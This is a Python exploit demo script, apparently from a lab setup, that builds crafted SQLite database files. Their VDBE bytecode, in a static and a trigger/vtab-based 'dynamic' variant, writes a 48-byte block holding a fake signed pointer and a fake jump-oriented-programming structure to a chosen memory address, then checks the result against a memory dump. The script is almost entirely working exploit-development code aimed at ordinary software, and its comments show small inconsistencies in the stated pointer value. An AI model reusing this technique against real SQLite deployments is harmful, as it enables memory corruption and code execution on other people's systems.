#!/usr/bin/env python3
"""exp_demo.py - clean demo: one run writes a 48-byte block at a chosen address
(simulated writable dsc zone = canary page) that contains
  - a "neighbour slot" (8 bytes, e.g. the content of a signed-pointer slot), and
  - a 40-byte fake structure (fields for a JOP stage).
Done twice: static mount (Vdbe pc=0, 21 opcodes -> 72-byte capacity) and
dynamic mount (trigger + vtabs, Vdbe pc=4, trampoline Goto(0) -> 52-byte capacity).

Layout at CAN+0x00 (12 dwords = 48 bytes):
  +0x00  slot      : 0x0000000000E91307   (fake signed pointer, 8 bytes)
  +0x08  struct    : 40 bytes
"""
import os, sys
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_w80, lab

# 48 bytes = 12 big-endian dwords as written into memory (memory dword v ->
# dump shows v.to_bytes(4,'little')).
#   slot   : 0x0000000019E91307  (bytes 00 00 00 00 19 e9 13 07)
#   struct : [fn=0x0000000019E91307? no: slot is the pointer; struct fields:]
#            +0x08 fn    = 0x0000000019E91307
#            +0x10 x0    = 0x0000000000001234
#            +0x18 arg1  = 0x41424344
#            +0x20 arg2  = 0x45464748
#            +0x28 flags = 0x00000003
WORDS = [
    0x19E91307, 0x00000000,        # +0x00 "slot" (8 o): 0x0000000019E91307
    0x19E91307, 0x00000000,        # +0x08 struct.fn   (8 o): copied signed ptr
    0x00001234, 0x00000000,        # +0x10 struct.x0   (8 o)
    0x41424344, 0x45464748,        # +0x18 struct.args (8 o)
    0x00000003, 0x00000000,        # +0x20 struct.flags
    0x11223344, 0x55667788,        # +0x28 tail (8 o)
]
# memory dword k = WORDS[k] (little-endian bytes in the dump: 07 13 e9 19 for
# +0x00).  The 8-byte value at +0x00 (low dword first) is 0x0000000019E91307.


def verify_dump(got, tag):
    ok = all(got[4 * k:4 * k + 4] == v.to_bytes(4, 'little') for k, v in enumerate(WORDS))
    print('%s: 12 dwords (48 bytes) at CAN+0x00: %s' % (tag, 'OK' if ok else 'FAIL'))
    print(lab.hexdump(got, 0, 0x30))
    return ok


def main():
    results = []
    # ---- static mount ------------------------------------------------------
    pay = gen_w80.payload_static(lab.CAN, WORDS)
    ok, est, out = gen_w80.check(pay)
    print('static: framing=%s ops=%d' % (ok, 1 + len(WORDS) + 1))
    assert ok
    db = os.path.join(lab.WORK, 'demo_s.db')
    gen_w80.build_static(db, pay)
    p = lab.run(db, os.path.join(lab.WORK, 'odemo_s.db'), {'W80_DUMP': '1', 'NB_SETCOOKIE': '1'})
    print('static:', p.stdout.strip()[:100])
    got = lab.parse_dump(p.stderr).get('canary1')
    results.append(got is not None and verify_dump(got, 'static mount'))
    # ---- dynamic mount (goto0 trampoline, SQL-patched pivot) ----------------
    payd = gen_w80.payload_tramp(0, WORDS, mode='goto0', pivot_p3=0)
    okd, est, out = gen_w80.check(payd)
    assert okd and len(WORDS) == 12          # goto0 capacity: 13 dwords incl. Halt
    import gen_pw
    src = os.path.join(lab.WORK, 'src_demo_d.db'); dbd = os.path.join(lab.WORK, 'demo_d.db')
    gen_pw.build(src, payd, 42, 1016, None)
    gen_w80.build_dyn(src, dbd, [(12, gen_w80.expr_const(lab.CAN - 36))], nrow=2)
    p = lab.run(dbd, os.path.join(lab.WORK, 'odemo_d.db'), {'W80_DUMP': '1', 'NB_SETCOOKIE': '1'})
    got = lab.parse_dump(p.stderr).get('canary1')
    results.append(got is not None and verify_dump(got, 'dynamic mount (goto0)'))
    print('ALL OK' if all(results) else 'SOME FAILED')
    return 0 if all(results) else 1


if __name__ == '__main__':
    sys.exit(main())
